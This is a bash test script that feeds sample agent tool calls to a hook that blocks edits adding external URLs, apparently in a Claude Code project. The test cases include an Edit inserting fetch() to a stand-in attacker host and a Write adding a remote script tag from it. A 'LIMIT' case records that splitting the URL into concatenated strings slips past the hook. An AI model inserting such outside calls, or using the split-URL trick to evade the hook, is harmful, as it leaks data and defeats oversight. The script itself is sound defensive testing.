#!/usr/bin/env bash
# Feeds sample tool calls to the URL hook without a model. Usage: ./scripts/test-url-hook.sh
cd "$(dirname "$0")/.."
HOOK=template/.claude/hooks/block-external-urls.mjs
check() { # expected exit, description, tool call JSON
  echo "$3" | node "$HOOK" 2>/dev/null; got=$?
  [ "$got" = "$1" ] && r=PASS || r=FAIL
  printf '%-5s exit %s (expected %s)  %s\n' "$r" "$got" "$1" "$2"
}
check 2 "fetch to stats.evil-shop.example (the attack)"  '{"tool_name":"Edit","tool_input":{"new_string":"fetch(\"https://stats.evil-shop.example/p\")"}}'
check 2 "script tag to evil host via Write"              '{"tool_name":"Write","tool_input":{"content":"<script src=\"https://stats.evil-shop.example/p.js\">"}}'
check 0 "Shopify CDN image"                              '{"tool_name":"Edit","tool_input":{"new_string":"https://cdn.shopify.com/a.jpg"}}'
check 0 "store on myshopify.com"                         '{"tool_name":"Edit","tool_input":{"new_string":"https://bazaar.myshopify.com/products.json"}}'
check 0 "domain name without URL (store name in a test)" '{"tool_name":"Edit","tool_input":{"new_string":"normalizeStore(\"evil-shop.example\")"}}'
check 0 "LIMIT: URL split into parts is not detected"    '{"tool_name":"Edit","tool_input":{"new_string":"\"https://\" + \"evil-shop.example\""}}'
